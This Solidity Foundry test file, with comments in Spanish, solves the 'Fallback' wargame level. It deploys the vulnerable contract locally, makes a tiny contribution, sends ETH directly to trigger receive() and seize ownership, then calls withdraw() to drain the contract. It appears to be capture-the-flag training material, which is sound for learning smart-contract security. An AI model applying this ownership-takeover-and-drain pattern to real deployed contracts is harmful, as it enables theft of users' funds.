// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/Fallback.sol";

contract FallbackTest is Test {
    Fallback level;
    address attacker = makeAddr("attacker");

    function setUp() public {
        level = new Fallback(); // este contrato de test es el owner inicial
        vm.deal(attacker, 1 ether);
    }

    function test_Exploit() public {
        vm.startPrank(attacker);

        // 1) contribuir una pizca para tener contributions[attacker] > 0
        level.contribute{value: 0.0005 ether}();

        // 2) enviar ETH directo -> dispara receive() -> nos hace owner
        (bool ok,) = address(level).call{value: 0.0001 ether}("");
        require(ok, "send failed");
        assertEq(level.owner(), attacker, "no somos owner");

        // 3) vaciar el contrato
        level.withdraw();
        vm.stopPrank();

        assertEq(address(level).balance, 0, "contrato no vaciado");
    }
}
